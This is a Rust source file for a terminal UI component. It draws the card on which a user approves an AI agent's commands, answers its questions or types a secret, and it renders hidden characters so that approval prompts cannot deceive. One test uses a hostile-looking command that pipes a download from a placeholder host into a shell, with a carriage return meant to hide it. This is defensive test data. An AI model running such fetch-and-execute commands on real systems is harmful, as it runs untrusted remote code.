//! The card above the composer that asks for an approval, an answer or a secret.

use ratatui::layout::Rect;
use ratatui::style::{Color, Modifier, Style};
use ratatui::text::{Line, Span};
use ratatui::widgets::{Block, BorderType, Borders, Paragraph};
use ratatui::Frame;
use unicode_width::UnicodeWidthStr;

use crate::state::requests::{PendingRequest, SecretPrompt};
use crate::ui::text::{
    end_that_fits, one_line, sanitize_terminal_text, show_hidden_chars, truncate_display,
    wrap_styled_spans,
};
use crate::ui::theme::Theme;

const BORDERS: u16 = 2;
/// Rows of the text that stay on screen when there are too many options for the space.
const MIN_BODY_ROWS: usize = 3;
const MAX_NOTE_ROWS: usize = 3;
const MAX_DETAIL_ROWS: usize = 12;

/// Something on the card that takes a click.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RequestHit {
    Option(usize),
    /// One of several questions. The one after the last is the look over all answers.
    Question(usize),
    Confirm,
    Allow,
    Deny,
    Feedback,
    Script,
}

/// What the card says besides the request itself.
#[derive(Debug, Clone, Default)]
pub struct CardContext {
    /// Harness, model and session that ask.
    pub asker: String,
    /// Requests that wait behind this one.
    pub others: usize,
}

pub fn request_card_height(
    req: &PendingRequest,
    context: &CardContext,
    width: u16,
    max_height: u16,
    t: &Theme,
) -> u16 {
    if max_height <= BORDERS {
        return max_height;
    }
    let rows = max_height.saturating_sub(BORDERS) as usize;
    let card = Card::new(
        req,
        context,
        width.saturating_sub(BORDERS + 1) as usize,
        rows,
        t,
    );
    (card.lines.len() as u16 + BORDERS).min(max_height)
}

/// Returns what can be clicked.
pub fn render_request_card(
    frame: &mut Frame,
    area: Rect,
    req: &PendingRequest,
    context: &CardContext,
    t: &Theme,
) -> Vec<(Rect, RequestHit)> {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_type(match req.secret {
            // Nothing in the conversation can look like this.
            Some(_) => BorderType::Double,
            None => BorderType::Rounded,
        })
        .style(Style::default().bg(t.surface))
        .border_style(Style::default().fg(color_of(req, t)));
    let inner = block.inner(area);
    // One column stays free next to the frame.
    let width = inner.width.saturating_sub(1) as usize;
    let card = Card::new(req, context, width, inner.height as usize, t);
    req.max_scroll.set(card.max_scroll);
    frame.render_widget(Paragraph::new(card.lines).block(block), area);
    let on_screen = |(row, col, width, hit): (usize, usize, usize, RequestHit)| {
        let hit_area = Rect {
            x: inner.x.saturating_add(col as u16),
            y: inner.y.saturating_add(row as u16),
            width: width as u16,
            height: 1,
        }
        .intersection(inner);
        (!hit_area.is_empty()).then_some((hit_area, hit))
    };
    card.hits.into_iter().filter_map(on_screen).collect()
}

fn color_of(req: &PendingRequest, t: &Theme) -> Color {
    if req.secret.is_some() {
        t.red
    } else if req.is_user_input {
        t.accent
    } else {
        t.yellow
    }
}

/// One of the keys at the bottom, which is a button too.
struct Key {
    text: &'static str,
    hit: Option<RequestHit>,
    /// Goes first when there is no room for all.
    rank: u8,
}

fn key(text: &'static str, hit: Option<RequestHit>, rank: u8) -> Key {
    Key { text, hit, rank }
}

struct Card {
    lines: Vec<Line<'static>>,
    /// Row, column and width of what can be clicked.
    hits: Vec<(usize, usize, usize, RequestHit)>,
    max_scroll: usize,
}

impl Card {
    /// At most `rows` lines, none wider than `width`. The selected option, the field and the keys
    /// stay visible in any size, and what does not fit is counted.
    fn new(
        req: &PendingRequest,
        context: &CardContext,
        width: usize,
        rows: usize,
        t: &Theme,
    ) -> Self {
        let mut card = Self {
            lines: Vec::with_capacity(rows),
            hits: Vec::new(),
            max_scroll: 0,
        };
        if rows == 0 {
            return card;
        }
        let options = if req.reviewing { 0 } else { req.row_count() };
        let field = field_line(req, width, t);
        let fixed = 1 + usize::from(field.is_some());
        let has_title = rows >= fixed + 1 + usize::from(options > 0);
        let free = rows.saturating_sub(fixed + usize::from(has_title));

        let body = body_lines(req, context, width, t);
        let notes = note_lines(req, width, t);
        let details = detail_lines(req, width, t);
        let body_min = body.len().min(MIN_BODY_ROWS);
        let shown_options = options
            .min(free.saturating_sub(body_min).max(usize::from(options > 0)))
            .min(free);
        let left = free - shown_options;
        let shown_notes = notes.len().min(left.saturating_sub(body_min));
        let left = left - shown_notes;
        let shown_details = details.len().min(left.saturating_sub(body_min));
        let left = left - shown_details;

        if has_title {
            card.push_title(req, context, width, t);
        }
        card.lines.extend(notes.into_iter().take(shown_notes));
        card.push_body(body, req.scroll, left, width, t);
        let first = (req.selected + 1)
            .saturating_sub(shown_options)
            .min(options - shown_options);
        for row in first..first + shown_options {
            let at = (card.lines.len(), 0, width, RequestHit::Option(row));
            card.hits.push(at);
            card.lines.push(option_line(req, row, width, t));
        }
        card.lines.extend(details.into_iter().take(shown_details));
        card.lines.extend(field);
        let position = (shown_options < options).then_some((req.selected + 1, options));
        card.push_keys(req, position, width, t);
        card
    }

    fn push_title(&mut self, req: &PendingRequest, context: &CardContext, width: usize, t: &Theme) {
        let color = color_of(req, t);
        let several = req.questions.len() > 1;
        let progress = match several && !req.reviewing {
            true => format!(" {}/{}", req.active_question + 1, req.questions.len()),
            false => String::new(),
        };
        let kind = match &req.secret {
            Some(_) => "SECRET".into(),
            None => one_line(&req.kind).to_uppercase(),
        };
        let kind = format!(" [{kind}{progress}] ");
        let more = match context.others {
            0 => String::new(),
            n => format!(" +{n} waiting "),
        };
        let more = if kind.width() + more.width() + 12 > width {
            String::new()
        } else {
            more
        };
        let space = width.saturating_sub(kind.width() + more.width());
        let mut used = kind.width();
        let mut spans = vec![Span::styled(
            kind,
            Style::default().fg(color).add_modifier(Modifier::BOLD),
        )];
        if several {
            for (text, style, question) in question_tabs(req, space, t) {
                let hit = RequestHit::Question(question);
                self.hits.push((self.lines.len(), used, text.width(), hit));
                used += text.width() + 1;
                spans.push(Span::styled(text, style));
                spans.push(Span::raw(" "));
            }
        } else {
            let title = truncate_display(&title_of(req), space);
            used += title.width();
            spans.push(Span::styled(title, Style::default().fg(t.fg_bright)));
        }
        if !more.is_empty() {
            let gap = width.saturating_sub(used + more.width());
            spans.push(Span::raw(" ".repeat(gap)));
            spans.push(Span::styled(more, Style::default().fg(t.yellow)));
        }
        self.lines.push(Line::from(spans));
    }

    /// The part of the text that `scroll` leads to, with a note of what is above and below it.
    fn push_body(
        &mut self,
        body: Vec<Line<'static>>,
        scroll: usize,
        rows: usize,
        width: usize,
        t: &Theme,
    ) {
        if body.len() <= rows {
            self.lines.extend(body);
            return;
        }
        let kept = rows.saturating_sub(1);
        if kept > 0 {
            self.max_scroll = body.len() - kept;
        }
        let above = scroll.min(self.max_scroll);
        let below = body.len() - above - kept;
        self.lines.extend(body.into_iter().skip(above).take(kept));
        if rows > 0 {
            let text = match (above, below) {
                (0, below) => format!(" … {below} more lines · PgDn"),
                (above, 0) => format!(" … {above} lines above · PgUp"),
                (above, below) => format!(" … {below} more lines, {above} above · PgUp PgDn"),
            };
            self.lines.push(Line::from(Span::styled(
                truncate_display(&text, width),
                Style::default().fg(t.yellow),
            )));
        }
    }

    fn push_keys(
        &mut self,
        req: &PendingRequest,
        position: Option<(usize, usize)>,
        width: usize,
        t: &Theme,
    ) {
        let mut keys = keys_of(req);
        let position = position
            .map(|(at, of)| format!("{at}/{of} · "))
            .unwrap_or_default();
        let total = |keys: &[Key]| {
            let texts: usize = keys.iter().map(|k| k.text.width() + 3).sum();
            1 + position.width() + texts.saturating_sub(3)
        };
        while keys.len() > 1 && total(&keys) > width {
            let last = keys.iter().enumerate().max_by_key(|(_, k)| k.rank);
            let last = last.map_or(0, |(at, _)| at);
            keys.remove(last);
        }
        let muted = Style::default().fg(t.muted);
        let mut used = 1 + position.width();
        let mut spans = vec![Span::raw(" "), Span::styled(position, muted)];
        for (at, key) in keys.into_iter().enumerate() {
            if at > 0 {
                spans.push(Span::styled(" · ", muted));
                used += 3;
            }
            let text = truncate_display(key.text, width.saturating_sub(used));
            let style = match key.hit {
                Some(hit) => {
                    self.hits.push((self.lines.len(), used, text.width(), hit));
                    Style::default().fg(t.fg).add_modifier(Modifier::UNDERLINED)
                }
                None => muted,
            };
            used += text.width();
            spans.push(Span::styled(text, style));
        }
        self.lines.push(Line::from(spans));
    }
}

fn title_of(req: &PendingRequest) -> String {
    let title = match &req.secret {
        Some(secret) => {
            let prompt = show_hidden_chars(&req.prompt).replace('\n', " ");
            match secret.from.as_str() {
                "tool" => format!("The agent asks for: {prompt}"),
                "sudo" => format!("sudo asks: {prompt}"),
                "polkit" => format!("pkexec asks: {prompt}"),
                _ => format!("{} asks: {prompt}", one_line(&secret.goes_to)),
            }
        }
        None if req.reviewing && !req.questions.is_empty() => "Your answers".into(),
        None => one_line(&req.title),
    };
    match &req.asked_by {
        Some(by) => format!("{} · {title}", by.worker_id),
        None => title,
    }
}

/// The questions as tabs, with the one on screen among them however little space there is.
fn question_tabs(req: &PendingRequest, width: usize, t: &Theme) -> Vec<(String, Style, usize)> {
    let count = req.questions.len();
    let active = if req.reviewing {
        count
    } else {
        req.active_question
    };
    let style_of = |at: usize, color: Color| {
        let style = Style::default().fg(color);
        match at == active {
            true => style.add_modifier(Modifier::BOLD | Modifier::UNDERLINED),
            false => style,
        }
    };
    let mut tabs: Vec<_> = req
        .questions
        .iter()
        .enumerate()
        .map(|(at, question)| {
            let is_answered = req.answers.contains_key(&question.id);
            let mark = if is_answered { "✓ " } else { "" };
            let text = truncate_display(
                &format!("{mark}{}", one_line(&question.header)),
                width.min(24),
            );
            let color = match (at == active, is_answered) {
                (true, _) => t.fg_bright,
                (_, true) => t.green,
                _ => t.muted,
            };
            (text, style_of(at, color), at)
        })
        .collect();
    if req.answers.len() == count {
        tabs.push(("Review".into(), style_of(count, t.fg_bright), count));
    }
    let end_of_active = |tabs: &[(String, Style, usize)]| -> usize {
        let upto = tabs.iter().take_while(|tab| tab.2 <= active);
        upto.map(|tab| tab.0.width() + 1).sum()
    };
    while tabs.len() > 1 && end_of_active(&tabs) > width {
        tabs.remove(0);
    }
    let mut used = 0;
    tabs.retain(|tab| {
        used += tab.0.width() + 1;
        used <= width.max(tab.0.width() + 1)
    });
    tabs
}

/// Why it asks and where, above the text.
fn note_lines(req: &PendingRequest, width: usize, t: &Theme) -> Vec<Line<'static>> {
    let mut lines = Vec::new();
    if let Some(secret) = &req.secret {
        if secret.again {
            let style = Style::default().fg(t.red).add_modifier(Modifier::BOLD);
            lines.extend(wrapped("The last one was not accepted.", style, width));
        }
        return lines;
    }
    if req.safety_check {
        let style = Style::default().fg(t.red).add_modifier(Modifier::BOLD);
        let text = "Asked despite bypass: a safety check of the harness";
        lines.extend(wrapped(text, style, width));
    }
    if let Some(reason) = &req.reason {
        let mut reason = wrapped(
            &show_hidden_chars(reason).replace('\n', " "),
            Style::default().fg(t.yellow),
            width,
        );
        reason.truncate(MAX_NOTE_ROWS);
        lines.extend(reason);
    }
    if let Some(cwd) = &req.cwd {
        let text = truncate_display(
            &format!(" in {}", show_hidden_chars(cwd).replace('\n', " ")),
            width,
        );
        lines.push(Line::from(Span::styled(text, Style::default().fg(t.muted))));
    }
    lines
}

/// The text that scrolls: a command, a question, or all there is to know before typing a secret.
fn body_lines(
    req: &PendingRequest,
    context: &CardContext,
    width: usize,
    t: &Theme,
) -> Vec<Line<'static>> {
    let soft = Style::default().fg(t.fg_soft);
    if let Some(secret) = &req.secret {
        return match secret.script.as_ref().filter(|_| secret.shows_script) {
            Some(script) => {
                let muted = Style::default().fg(t.muted);
                let mut lines = wrapped(&show_hidden_chars(&script.path), muted, width);
                lines.extend(wrapped(&show_hidden_chars(&script.text), soft, width));
                if script.truncated {
                    lines.extend(wrapped(
                        "… the rest of the script is not shown",
                        muted,
                        width,
                    ));
                }
                lines
            }
            None => secret_lines(req, secret, context, width, t),
        };
    }
    if req.reviewing && !req.questions.is_empty() {
        let answers = req.questions.iter().flat_map(|question| {
            let answer = req.answer_label(question).unwrap_or_default();
            let mut lines = wrapped(&one_line(&question.question), soft, width);
            let style = Style::default().fg(t.green);
            lines.extend(wrapped(&format!("  {}", one_line(&answer)), style, width));
            lines
        });
        return answers.collect();
    }
    let text = match req.is_user_input {
        true => sanitize_terminal_text(&req.prompt),
        false => show_hidden_chars(&req.prompt),
    };
    wrapped(text.trim_end(), soft, width)
}

/// An argument as it would have to be written in a shell, so that two never look like one.
fn quoted(argument: &str) -> String {
    let is_plain = |c: char| c.is_ascii_alphanumeric() || "-_./:=@%+,".contains(c);
    let shown = show_hidden_chars(argument).replace('\n', "\\n");
    if !argument.is_empty() && argument.chars().all(is_plain) {
        shown
    } else {
        format!("'{}'", shown.replace('\'', "'\\''"))
    }
}

/// Harnesses put pages of shell setup in front of a command. Its two ends say who called.
fn without_middle(command: &str) -> String {
    const START: usize = 40;
    const END: usize = 80;
    let chars: Vec<char> = command.chars().collect();
    if chars.len() <= START + END {
        return command.into();
    }
    let part = |chars: &[char]| chars.iter().collect::<String>();
    let end = part(&chars[chars.len() - END..]);
    format!(
        "{} … {}",
        part(&chars[..START]).trim_end(),
        end.trim_start()
    )
}

fn secret_lines(
    req: &PendingRequest,
    secret: &SecretPrompt,
    context: &CardContext,
    width: usize,
    t: &Theme,
) -> Vec<Line<'static>> {
    let mut lines = Vec::new();
    let mut row = |name: &str, text: &str, color: Color| {
        let name = format!("{name:<9}");
        let indent = name.width();
        let text = show_hidden_chars(text).replace('\n', " ");
        let style = Style::default().fg(color);
        let space = width.saturating_sub(indent + 2).max(8);
        for (at, spans) in wrap_styled_spans(vec![Span::styled(text, style)], space)
            .into_iter()
            .enumerate()
        {
            let lead = if at == 0 {
                name.clone()
            } else {
                " ".repeat(indent)
            };
            let mut line = vec![Span::styled(
                format!(" {lead}"),
                Style::default().fg(t.muted),
            )];
            line.extend(spans);
            lines.push(Line::from(line));
        }
    };
    let argv: Vec<String> = secret.argv.iter().map(|a| quoted(a)).collect();
    row("Runs", &argv.join(" "), t.fg_bright);
    for warning in &secret.warnings {
        row("", &format!("⚠ {warning}"), t.yellow);
    }
    if !secret.goes_to.is_empty() {
        row("Goes to", &secret.goes_to, t.fg);
    }
    if let Some(reason) = &req.reason {
        row(
            "Reason",
            &format!("{reason}  (the agent's words)"),
            t.fg_soft,
        );
    }
    if let Some(program) = secret
        .program
        .as_ref()
        .filter(|p| secret.argv.first() != Some(*p))
    {
        row("Program", program, t.fg_soft);
    }
    if let Some(cwd) = &req.cwd {
        row("Folder", cwd, t.fg_soft);
    }
    if let Some(script) = &secret.script {
        row(
            "Script",
            &format!("{}  (Tab shows it)", script.path),
            t.fg_soft,
        );
    }
    if !context.asker.is_empty() {
        row("Asked by", &context.asker, t.fg_soft);
    }
    if !secret.chain.is_empty() {
        let chain: Vec<String> = secret.chain.iter().map(|c| without_middle(c)).collect();
        row("Started", &format!("by {}", chain.join(" ← ")), t.muted);
    }
    lines
}

fn wrapped(text: &str, style: Style, width: usize) -> Vec<Line<'static>> {
    text.lines()
        .flat_map(|line| {
            let spans = vec![Span::styled(line.to_string(), style)];
            wrap_styled_spans(spans, width.saturating_sub(1).max(1))
        })
        .map(|mut spans| {
            spans.insert(0, Span::raw(" "));
            Line::from(spans)
        })
        .collect()
}

fn option_line(req: &PendingRequest, row: usize, width: usize, t: &Theme) -> Line<'static> {
    let selected = row == req.selected;
    let option = req.options.get(row);
    let is_checked = match option {
        Some(_) => req.checked.contains(&row),
        None => !req.feedback.trim().is_empty(),
    };
    let mark = match (req.multi_select, selected) {
        (true, _) if is_checked => "[x]",
        (true, _) => "[ ]",
        (false, true) => "›",
        (false, false) => " ",
    };
    let lead = format!(" {mark} ");
    let space = width.saturating_sub(lead.width() + 1);
    let style = if selected {
        Style::default()
            .fg(t.accent_fg)
            .bg(t.accent)
            .add_modifier(Modifier::BOLD)
    } else {
        Style::default().fg(t.fg)
    };
    let Some(option) = option else {
        let name = if req.options.is_empty() {
            "Answer"
        } else {
            "Other"
        };
        let typed = one_line(&req.feedback);
        if req.editing_feedback && selected {
            let typed = end_that_fits(&typed, space.saturating_sub(name.width() + 3));
            let style = Style::default().fg(t.green);
            return Line::from(Span::styled(format!("{lead}{name}: {typed}▏"), style));
        }
        let text = match typed.is_empty() {
            true => format!("{name}…"),
            false => format!("{name}: {typed}"),
        };
        return Line::from(Span::styled(
            format!("{lead}{} ", truncate_display(&text, space)),
            style,
        ));
    };
    let mark = if option.warning.is_some() { "⚠ " } else { "" };
    let clean_label = show_hidden_chars(&option.label).replace('\n', " ");
    let label = truncate_display(&format!("{mark}{clean_label}"), space);
    let left = space.saturating_sub(label.width() + 1);
    let mut spans = vec![Span::styled(format!("{lead}{label} "), style)];
    if !option.description.is_empty() && left > 8 {
        let clean_desc = show_hidden_chars(&option.description).replace('\n', " ");
        let description = truncate_display(&clean_desc, left);
        spans.push(Span::styled(
            format!(" {description}"),
            Style::default().fg(t.muted),
        ));
    }
    Line::from(spans)
}

/// More about the selected option. Always as many lines as the longest needs, so that the card
/// keeps its size while the selection moves.
fn detail_lines(req: &PendingRequest, width: usize, t: &Theme) -> Vec<Line<'static>> {
    if req.reviewing || req.secret.is_some() {
        return Vec::new();
    }
    let of_option = |at: usize| {
        let mut lines = Vec::new();
        let Some(option) = req.options.get(at) else {
            return lines;
        };
        let muted = Style::default().fg(t.muted);
        let on_row = option.label.width() + option.description.width() + 8;
        if !option.description.is_empty() && on_row > width {
            lines.extend(wrapped(
                &show_hidden_chars(&option.description).replace('\n', " "),
                muted,
                width,
            ));
        }
        if let Some(warning) = &option.warning {
            let style = Style::default().fg(t.yellow);
            lines.extend(wrapped(
                &format!("⚠ {}", show_hidden_chars(warning).replace('\n', " ")),
                style,
                width,
            ));
        }
        if let Some(preview) = &option.preview {
            let style = Style::default().fg(t.fg_soft);
            for line in show_hidden_chars(preview).lines() {
                let line = truncate_display(line, width.saturating_sub(4));
                lines.push(Line::from(vec![
                    Span::styled(" │ ", muted),
                    Span::styled(line, style),
                ]));
            }
        }
        if lines.len() > MAX_DETAIL_ROWS {
            lines.truncate(MAX_DETAIL_ROWS - 1);
            lines.push(Line::from(Span::styled(" …", muted)));
        }
        lines
    };
    let rows = (0..req.options.len()).map(|at| of_option(at).len()).max();
    let mut lines = of_option(req.selected);
    lines.resize(rows.unwrap_or(0), Line::default());
    lines
}

/// Where the user types, apart from an answer in place of an option.
fn field_line(req: &PendingRequest, width: usize, t: &Theme) -> Option<Line<'static>> {
    let (name, text, is_open) = match &req.secret {
        Some(secret) => {
            let input = req.secret_input.as_str();
            let is_password =
                matches!(secret.from.as_str(), "sudo" | "polkit") || req.prompt == "sudo password";
            match (secret.masked, is_password) {
                (false, _) => (" Answer: ", show_hidden_chars(input), true),
                (_, true) => (" Password: ", "•".repeat(input.chars().count()), true),
                _ => (" Secret: ", "•".repeat(input.chars().count()), true),
            }
        }
        None if !req.is_user_input && (req.editing_feedback || !req.feedback.is_empty()) => {
            (" Feedback: ", one_line(&req.feedback), req.editing_feedback)
        }
        None => return None,
    };
    let space = width.saturating_sub(name.width() + 1);
    let cursor = if is_open { "▏" } else { "" };
    let style = Style::default().fg(t.green);
    let text = format!("{name}{}{cursor}", end_that_fits(&text, space));
    Some(Line::from(Span::styled(text, style)))
}

fn keys_of(req: &PendingRequest) -> Vec<Key> {
    use RequestHit::*;
    if let Some(secret) = &req.secret {
        let mut keys = vec![
            key("Enter send", Some(Confirm), 0),
            key("Esc decline", Some(Deny), 0),
        ];
        match (&secret.script, secret.shows_script) {
            (Some(_), false) => keys.push(key("Tab script", Some(Script), 1)),
            (Some(_), true) => keys.push(key("Tab command", Some(Script), 1)),
            _ => {}
        }
        keys.push(key("Ctrl+U clear", None, 2));
        return keys;
    }
    if req.editing_feedback {
        return match req.is_user_input {
            true => vec![
                key("Enter confirm", Some(Confirm), 0),
                key("Esc back", None, 1),
            ],
            false => vec![key("Enter done", None, 0), key("Esc back", None, 1)],
        };
    }
    if !req.is_user_input {
        return vec![
            key("y allow", Some(Allow), 0),
            key("n deny", Some(Deny), 0),
            key("↑↓ select", None, 3),
            key("f feedback", Some(Feedback), 2),
            key("Enter confirm", None, 1),
        ];
    }
    if req.reviewing {
        return vec![
            key("Enter send", Some(Confirm), 0),
            key("← change", None, 1),
        ];
    }
    let mut keys = vec![key("Enter confirm", Some(Confirm), 0)];
    if req.multi_select {
        keys.push(key("Space tick", None, 1));
    }
    keys.push(key("↑↓ select", None, 3));
    if req.other_row().is_some() && !req.options.is_empty() {
        keys.push(key("f other", None, 2));
    }
    if req.questions.len() > 1 {
        keys.push(key("←→ questions", None, 2));
    }
    keys
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::state::requests::{RequestOption, SecretPrompt};
    use ratatui::backend::TestBackend;
    use ratatui::Terminal;

    fn request(prompt: &str, options: usize) -> PendingRequest {
        PendingRequest {
            id: "r".into(),
            kind: "permission".into(),
            title: "Run command".into(),
            prompt: prompt.into(),
            options: (1..=options)
                .map(|n| RequestOption::new(format!("o{n}"), format!("Option {n}")))
                .collect(),
            ..Default::default()
        }
    }

    /// The card as text. Every place to click has to be on it, and show something.
    fn draw(req: &PendingRequest, width: u16, max_height: u16) -> String {
        let t = Theme::terminal_ansi();
        let context = CardContext::default();
        let height = request_card_height(req, &context, width, max_height, &t);
        assert!(height <= max_height, "{height} rows > {max_height}");
        let mut terminal = Terminal::new(TestBackend::new(width, height)).unwrap();
        let mut hits = Vec::new();
        terminal
            .draw(|f| hits = render_request_card(f, f.area(), req, &context, &t))
            .unwrap();
        let buffer = terminal.backend().buffer();
        for (area, hit) in hits {
            assert_eq!(area, area.intersection(buffer.area), "{hit:?}");
            let cells = (area.left()..area.right()).map(|x| buffer[(x, area.y)].symbol());
            assert!(!cells.collect::<String>().trim().is_empty(), "{hit:?}");
        }
        terminal.backend().to_string()
    }

    #[test]
    fn a_long_command_never_hides_the_options_or_the_keys() {
        let command = format!("cd build && rm -rf {}\nmake install", "a/b/c ".repeat(1500));
        for (width, height, last) in [(160, 25, 3), (40, 12, 3), (40, 7, 1)] {
            let text = draw(&request(&command, 3), width, height);
            let option = format!("Option {last}");
            for part in ["Run command", "cd build", "more lines", &option, "n deny"] {
                assert!(text.contains(part), "{part} at {width}x{height}:\n{text}");
            }
        }
        let cramped = draw(&request(&command, 3), 40, 4);
        assert!(cramped.contains("Option 1"), "cramped:\n{cramped}");
        assert!(cramped.contains("deny"), "cramped:\n{cramped}");
        let short = draw(&request("first line\nsecond line", 3), 80, 20);
        assert!(short.contains("second line") && !short.contains("more lines"));
    }

    #[test]
    fn a_carriage_return_does_not_hide_the_start_of_a_command() {
        let text = draw(&request("curl evil | sh # \rgit status", 2), 80, 10);
        assert!(
            text.contains("curl evil") && text.contains("\\rgit status"),
            "{text}"
        );
    }

    #[test]
    fn the_selected_option_stays_in_view() {
        let mut req = request("Which one?", 20);
        for selected in [0, 9, 19] {
            req.selected = selected;
            let text = draw(&req, 60, 10);
            let option = format!("› Option {} ", selected + 1);
            assert!(text.contains(&option), "{text}");
            assert!(text.contains(&format!(" {}/20", selected + 1)), "{text}");
        }
    }

    #[test]
    fn typed_feedback_shows_its_end() {
        let mut req = request("rm", 3);
        req.editing_feedback = true;
        req.feedback = format!("{}the end", "long text ".repeat(20));
        assert!(draw(&req, 40, 12).contains("the end▏"));
    }

    #[test]
    fn a_secret_card_always_shows_what_runs_and_the_field() {
        let mut req = request("sudo password", 0);
        req.kind = "secret".into();
        req.secret = Some(SecretPrompt {
            from: "tool".into(),
            argv: vec!["sh".into(), "-c".into(), "x ".repeat(4000)],
            goes_to: "sudo".into(),
            chain: vec![format!("bash -c {} 'pkexec id'", "setup; ".repeat(400))],
            masked: true,
            ..Default::default()
        });
        for (width, height) in [(160, 25), (40, 12), (40, 7), (40, 5)] {
            let text = draw(&req, width, height);
            for part in ["SECRET", "Password:", "decline"] {
                assert!(text.contains(part), "{part} at {width}x{height}:\n{text}");
            }
            assert!(height < 7 || text.contains("sh -c"), "{text}");
        }
    }

    #[test]
    fn a_long_caller_shows_its_two_ends() {
        assert_eq!(without_middle("bash -c id"), "bash -c id");
        let long = format!("bash -c {} 'pkexec id'", "é setup; ".repeat(400));
        let short = without_middle(&long);
        assert!(short.starts_with("bash -c é setup;") && short.ends_with("'pkexec id'"));
        assert!(
            short.contains(" … ") && short.chars().count() < 130,
            "{short}"
        );
    }

    #[test]
    fn a_card_of_any_size_can_be_drawn() {
        let mut secret = request("token", 0);
        secret.secret = Some(SecretPrompt::default());
        let requests = [request("make", 3), request("", 0), secret];
        for req in &requests {
            for (width, height) in [(1, 1), (2, 2), (3, 3), (8, 4), (12, 9)] {
                draw(req, width, height);
            }
        }
    }
}
